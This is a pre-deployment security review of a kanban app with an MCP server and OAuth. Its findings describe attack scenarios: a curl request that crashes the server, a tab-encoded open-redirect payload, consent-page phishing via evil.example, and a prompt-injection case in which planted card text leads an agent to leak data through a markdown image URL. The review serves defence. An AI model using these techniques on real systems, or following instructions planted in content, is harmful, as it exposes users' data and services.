# Security review

Reviewed on 2026-12-08, before the first deployment, at commit `bc52879` (core, MCP server with
OAuth 2.1, Planka import tool). Every file under `server/`, `shared/` and `tools/` was read in
full, plus the parts of `web/` that render text other people wrote or decide where the browser
goes. The fixes are in the same change as this file. `test/security.test.ts` and
`test/markdown.test.ts` have a test for every fixed finding of medium or higher and for most of the
low ones.

The setting the review assumes: a few people who trust each other with shared projects but not with
each other's private ones, their agents (personal tokens, MCP clients), the web UI reachable from
the internet behind a TLS proxy, and the MCP host reachable by an MCP client's servers. Hosts in the
examples are placeholders.

## Findings

| # | Severity | Finding | Status |
|---|---|---|---|
| 1 | High | A request target that is not a URL ends the process | fixed |
| 2 | High | A client that resets during the WebSocket upgrade ends the process | fixed |
| 3 | Medium | A WebSocket frame over the size limit ends the process | fixed |
| 4 | Medium | An open `/live` socket keeps streaming after its credential ended | fixed |
| 5 | Medium | The return path after login can lead to another site | fixed |
| 6 | Medium | No content security policy, framing or transport headers | fixed |
| 7 | Medium | Anonymous requests can store rows without bound | fixed |
| 8 | Medium | Markdown loads images from any host | fixed |
| 9 | Medium | The consent page asks about a name the app chose itself | fixed |
| 10 | Low | A replaced refresh token can be used without anyone noticing | fixed |
| 11 | Low | Cookies can be planted from a sibling subdomain | fixed |
| 12 | Low | A by-id 404 names the project it belongs to | fixed |
| 13 | Low | Malformed encoding answers 500 | fixed |
| 14 | Low | The identity provider's error text can forge log lines | fixed |
| 15 | Low | A link URL written past the API reaches the browser unchecked | fixed |
| 16 | Low | Development mode starts on any `PUBLIC_URL` | fixed |
| 17 | Low | Expired sessions are never deleted | fixed |
| 18 | Low | No request rate limit in the app | deployment |
| 19 | Low | Access outlives the group check | accepted |
| 20 | Low | Every credential has its person's full reach | accepted |
| 21 | Low | `/connect` puts a token that never expires into a URL | accepted |
| 22 | Low | Any member manages members; `/users` lists every email | accepted |
| 23 | Low | Uploads have no quota and are held in memory | accepted |
| 24 | Low | Base image and CI actions are pinned by tag | accepted |
| 25 | Low | The import matches people by an unverified email | accepted |
| 26 | Low | Card text reaches agents as tool output | accepted |
| 27 | Low | A reused authorization code does not revoke the first exchange | accepted |

### 1. A request target that is not a URL ends the process (High)

`GET // HTTP/1.1` is a valid request line. `new URL('//', 'http://local')` throws, and the server
parsed the target before its `try` block, so the error became an unhandled rejection. Node ends the
process on one. The WebSocket `upgrade` handler had the same line and threw synchronously.

Scenario: anyone who can reach the port sends one request, `curl --path-as-is https://kanban.example.com//`.
The process exits, every open socket drops, and the orchestrator restarts it. Repeated every few
seconds, the board is down for everyone. No login is needed.

Fix: `requestUrl()` in `server/app.ts` answers 400, in both handlers.

### 2. A client that resets during the WebSocket upgrade ends the process (High)

Node removes its own `error` listener from a socket when it emits `upgrade`. The server then awaits
a database lookup for the credential. A connection reset in that window raised `ECONNRESET` on a
socket with no listener, which is an uncaught exception.

Scenario: a client sends an upgrade request for `/api/v1/live` with any `Authorization: Bearer x`
header (so the lookup runs) and resets the connection at once. The process exits. No valid
credential is needed.

Fix: the `upgrade` handler attaches an `error` listener as its first statement and removes it when
`ws` takes the socket over.

### 3. A WebSocket frame over the size limit ends the process (Medium)

`ws` reports a frame over `maxPayload` (4 KiB here) or a protocol violation as an `error` event on
the socket object. Nothing listened, so it was an uncaught exception.

Scenario: anything that can open `/live`, including an app a person connected an hour ago, sends
one 5 KiB text frame. The process exits.

Fix: `server/live.ts` listens for `error`; `ws` closes that socket with code 1009 and the rest
carry on.

### 4. An open `/live` socket keeps streaming after its credential ended (Medium)

The credential was checked once, at the upgrade. Logging out, revoking a personal token or
disconnecting an app under Settings stopped API calls with that credential but not a socket already
open with it.

Scenario: a laptop with an agent token is lost. The owner revokes the token. The agent's open
socket keeps receiving every card, comment and description change of every project the owner is in,
for as long as the TCP connection lasts.

Fix: every ping tick (30 s) the server asks the database whether the stored session, token or
access token would still authenticate, with a query that renews nothing, and closes the socket with
code 4401 if not. For an OAuth access token this includes expiry and replacement by a refresh, so a
leaked access token streams for at most its hour. Clients refresh and reconnect with `since`.

### 5. The return path after login can lead to another site (Medium)

`/auth/login?return=` accepted any value that started with `/` but not `//` or `/\`. A browser
removes tabs from a URL before it reads it, so `/%09/evil.example` passed the check, went out in
the `Location` header with the tab in it, and was `//evil.example` to the browser: another host.

Scenario: a link `https://kanban.example.com/auth/login?return=/%09/evil.example/login` shows the
real host. The person signs in at the real identity provider and lands on a copy of the login page
on `evil.example`, which asks for the password again.

Fix: `safeLocalPath()` in `shared/urls.ts` parses the value as a browser does, requires the result
to stay on the site and returns the parsed path, never the raw text. The server, the login page and
the client-side redirect use it.

### 6. No content security policy, framing or transport headers (Medium)

Pages were served with `X-Content-Type-Options` only. The markdown renderer does not emit raw HTML
today, but nothing stood behind it: one renderer bug or one careless `innerHTML` would have been
full script execution with the person's session. Nothing forbade framing either; `SameSite=Lax`
keeps the cookie out of frames on other sites, but not out of frames on a sibling subdomain.

Scenario: another application on `other.example.com` has an XSS bug. Its page frames
`kanban.example.com/oauth/consent?request=...` with the person's session and overlays the Allow
button.

Fix: `securityHeaders()` in `server/config.ts` puts on every response: a policy that loads scripts,
styles, fonts and connections from this site only (`frame-ancestors 'none'`, `object-src 'none'`,
`base-uri 'none'`), `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`,
`Referrer-Policy: same-origin`, and HSTS when `PUBLIC_URL` is https. Attachment bytes keep their
own stricter `default-src 'none'; sandbox`. The built UI was loaded under the policy in a browser:
board, card detail, live socket and consent page work, and the console shows no violation.
`style-src` allows inline because the UI libraries write `<style>` elements at run time, and
`img-src` allows `https:` for avatars from the identity provider.

### 7. Anonymous requests can store rows without bound (Medium)

`POST /oauth/register` needs no login and stored up to 20 KB per call; rows nobody approved lived
for a day. `GET /auth/login` stored a login state per call for ten minutes. Nothing limited how many.

Scenario: a script posts registrations in a loop. At 200 requests a second that is over 300 GB of
client rows in a day; the database volume fills and every write on the board fails.

Fix: only the newest 1000 unapproved clients and the newest 2000 login states are kept. A flood
pushes out its own rows; an approved client is never dropped. A person's own registration would
have to be overtaken by 1000 newer ones between registering and approving to be lost.

### 8. Markdown loads images from any host (Medium)

`![x](https://any.host/p.png?d=...)` in a description or comment made every reader's browser fetch
that URL.

Scenario: an agent connected over MCP reads a card whose text contains instructions for it. It
follows them and writes a comment with an image whose URL carries text from another project of its
person. When any member opens the card, their browser delivers that text to the foreign host. The
same image tells that host who read the card, and when.

Fix: markdown shows an image only when it is an attachment of this site
(`/api/v1/attachments/<id>/content`, `isOwnImage()` in `shared/urls.ts`). Anything else becomes a
link that a person has to click. Pasted and dropped images were attachments already.

### 9. The consent page asks about a name the app chose itself (Medium)

Registration is open, and the consent page said "Allow {client_name} to use QUEST?". The
redirect origin stood below in small type.

Scenario: someone registers a client named `claude.ai` with the redirect URI
`https://evil.example/cb` and sends a person the authorize link. The page asks "Allow claude.ai to
use QUEST?". One click hands `evil.example` a code and, with it, the person's whole account.

Fix: the request now carries `displayName`, which for an https app is the host its code goes to,
and the page asks about that. The registered name appears below as the app's own claim ("It calls
itself ...; what you approve is evil.example"). A loopback app has no host to show; the page says it
is an app on this computer and to approve only what the person started.

### 10 to 17. Low, fixed

- **10. Refresh token reuse.** A stolen refresh token, used once, moved the connection to the thief
  for good; the app's next refresh failed and the person just logged in again. The grant now
  remembers the token before the last rotation. If that one is used again more than a minute after
  it was replaced, the connection is deleted for both sides. Inside the minute it is treated as the
  app repeating a request whose answer was lost.
- **11. Cookie prefix.** Over https the cookies are now `__Host-quest_session` and
  `__Host-quest_login`. A browser accepts a `__Host-` cookie only from the exact host, so a page
  on a sibling subdomain cannot set a session or a login state of its choosing here.
- **12. By-id 404s.** `PATCH /comments/7` on someone else's comment answered "No project SECRET".
  Comments, attachments, checklists, checklist items and columns of other projects now answer
  exactly like ids that do not exist.
- **13. Malformed encoding.** `%zz` in a path, in a cookie or in Basic credentials raised an
  uncaught `URIError` and answered 500 with a stack trace in the log. Paths and Basic credentials
  now answer 400 and 401; a malformed cookie from another application is ignored. A file read that
  fails after the headers went out now cuts the response instead of throwing.
- **14. Log forging.** `/auth/callback?error=x&error_description=...` wrote the description into
  the log, newlines included. It is now logged as one JSON string, cut at 300 characters.
- **15. Link URLs.** The API takes only http(s) link URLs, but the import tool writes rows directly
  and copied Planka's URL as it was. Links are now served with `url: null` unless it is http(s).
- **16. Development mode.** `NODE_ENV=development` has a login form that takes any user name. The
  server now refuses to start in that mode unless `PUBLIC_URL` is on localhost.
- **17. Expired sessions.** Rows stayed forever. Each login now deletes the expired ones.

### 18. No request rate limit in the app (Low, for the deployment)

The server does not count requests per client. Behind a tunnel and a reverse proxy it sees the
proxy's address, and a forwarded-for header is only as good as the proxy configuration it cannot
check. What a limit would protect is also narrow here: there is no password to guess (the identity
provider handles that), tokens and codes are 192 to 256 random bits and are looked up by hash, and
finding 7 bounds what anonymous requests can store.

Decision: rate-limit `/auth/`, `/oauth/` and `/mcp` at the reverse proxy, which sees the client.

### 19 to 27. Low, accepted

- **19. Access outlives the group check.** `OIDC_ALLOWED_GROUP` is checked at login. A session
  renews itself while in use, personal tokens never expire and an app connection lasts while it
  refreshes, so removing someone from the group does not lock them out. Accepted for a handful of
  known people. To lock an account out, delete its rows from `sessions`, `api_tokens` and
  `oauth_grants`; the next login then meets the group check.
- **20. Full reach per credential.** Tokens and app connections have no scopes: each acts as its
  person in every project. `scope` and `resource` from the OAuth request are stored and returned but
  not enforced, and an access token works on `/api/v1`, `/live` and `/mcp` alike. A token can also
  list and revoke its person's other tokens and connections. It cannot create tokens or approve
  apps; those need the browser session. Accepted: one server is the only resource, and the consent
  page says the app acts in every project.
- **21. `/connect`.** The older hand-off for desktop apps creates a personal token and sends it to
  `http://127.0.0.1:<port>/...?token=`. The token never expires and sits in a URL that the local
  listener may log. Only a process on the person's own machine can receive it, and the person has to
  confirm. Accepted while a client still uses it; the OAuth flow replaces it and it should be removed
  after that.
- **22. Members and the people list.** There are no roles: any member can add or remove any member
  (the last one stays), and `GET /users` returns every person's name and email to any logged-in
  person, because adding a member needs the list. Accepted by design.
- **23. Uploads.** 25 MB per file, no quota per person or project, and each upload is held in
  memory while it is checked. A member can fill the volume or, with many parallel uploads, the
  process memory. Accepted for trusted members; anonymous callers cannot upload.
- **24. Pinning.** The Dockerfile uses `node:24-alpine` and the CI workflow uses actions by major
  tag. A moved tag would change what is built. Accepted for now; pin by digest when the repository
  takes outside contributions.
- **25. Import matching.** The Planka import ties a Planka user to an existing account by email, and
  the identity provider's email claim is unverified. The tool prints every match and `bind` runs by
  hand, so the operator sees each pairing. Accepted.
- **26. Card text as tool output.** MCP tools return descriptions and comments other people or
  agents wrote, and a model may read them as instructions. This is inherent to an agent reading a
  shared board. What limits it: tools reach only the person's own projects, every write carries the
  connection's name as `via`, and finding 8 closed the one way out that needed no click.
- **27. Authorization code reuse.** A code works once, for two minutes, for the client that asked
  and only with its PKCE verifier. A second use fails, but the tokens from the first are not revoked
  as OAuth 2.1 suggests. Accepted: reuse needs the verifier, which never leaves the client.

## Reviewed without a finding

- **OIDC login.** Authorization code with PKCE (S256), `state` bound to the browser by a cookie,
  `nonce` checked, the ID token required and validated by `openid-client`. The group check fails
  closed when the claim is missing. The account is keyed on `sub`, never on email. A login always
  creates a new session id, so there is nothing to fixate. Logout deletes the session row and needs
  the app's own `Origin`.
- **Session cookie.** 256 random bits, stored as SHA-256, `HttpOnly`, `SameSite=Lax`, `Secure` when
  `PUBLIC_URL` is https.
- **Personal tokens.** 192 random bits, stored as SHA-256 and found by that hash, so there is no
  comparison to time. Created only from the browser session, shown once, revocation takes effect on
  the next request.
- **OAuth 2.1.** PKCE with S256 is mandatory. Redirect URIs must be https or http on a loopback
  address, with no fragment or credentials, and are matched exactly (any port on loopback, per RFC
  8252). An unknown client or redirect URI is never redirected to. Every authorization goes through
  the consent page, even for a client approved before. Approval needs the browser session, the
  app's own `Origin` and a JSON body, and is bound to the person who started it. Codes are single
  use and tied to the client; refresh tokens rotate; client secrets and PKCE values are compared in
  constant time. Metadata can only name the two configured hosts.
- **Authorization.** Every REST route resolves its object to a project and requires membership.
  Ids that cross projects were checked one by one: parent card, column, cover attachment, assignee,
  link, checklist item, comment author. Events, notifications, search and the live socket filter by
  current membership. MCP tools call the same handlers with the caller's identity and never accept
  the session cookie. `via` comes from the credential, not from the request.
- **CSRF and CORS.** A cookie write must carry the app's `Origin` and a JSON content type; uploads
  must carry an `Origin`. The API sends no CORS headers. `Access-Control-Allow-Origin: *` is only on
  the OAuth and MCP endpoints, which never read the cookie. The WebSocket upgrade checks `Origin`
  for cookie callers.
- **SQL.** Every value is a bound parameter. The few interpolated fragments are constants or names
  from a fixed list.
- **Attachments.** The bytes decide whether a file is an image (PNG, JPEG, GIF, WebP); everything
  else, SVG and HTML included, is served as a download with `nosniff` and a sandboxing policy.
  Stored names are random, so no path comes from a request. The file name in `Content-Disposition`
  is percent-encoded. The server reads image headers for width and height and does no other image
  processing.
- **Markdown.** No raw HTML. Link and image URLs pass `react-markdown`'s protocol filter. Card-key
  links are built from keys of the person's own projects, and the hover preview goes through the
  same membership check as any card read.
- **Static files.** The path is normalized and joined under the web directory; nothing outside it
  is reachable.
- **Logs and errors.** No token, code, secret or cookie value is logged. A 500 answers
  "Internal error" and nothing else.
- **Image.** Runs as the unprivileged `node` user. The application files are owned by root and not
  writable; only `/data` is. Development dependencies are not in the final stage.
- **Dependencies.** Three at run time (`openid-client`, `pg`, `ws`). `npm audit` reports no known
  vulnerability, with and without development dependencies.
- **Repository.** No secrets, hosts, addresses or personal paths in the tree or in the image and
  SVG metadata.

## What a deployment has to provide

- TLS at a reverse proxy, and `PUBLIC_URL` (and `MCP_PUBLIC_URL`) set to the https URLs.
- A request rate limit on `/auth/`, `/oauth/`, `/mcp` and `/uploads/` at that proxy (finding 18;
  `/uploads/` came later with the upload links of the MCP tool `attach`).
- On the `MCP_PUBLIC_URL` host, routes for `/mcp`, `/.well-known/` and `/oauth/` only.
- `OIDC_ALLOWED_GROUP` set, unless the identity provider itself admits only the right people.
- `NODE_ENV=production`, which the image sets.
- A container that cannot do more than the app needs: non-root (the image's default user), no
  added capabilities, no privilege escalation. The app writes only to `DATA_DIR`, so a read-only
  root file system should work; that was not tested here.
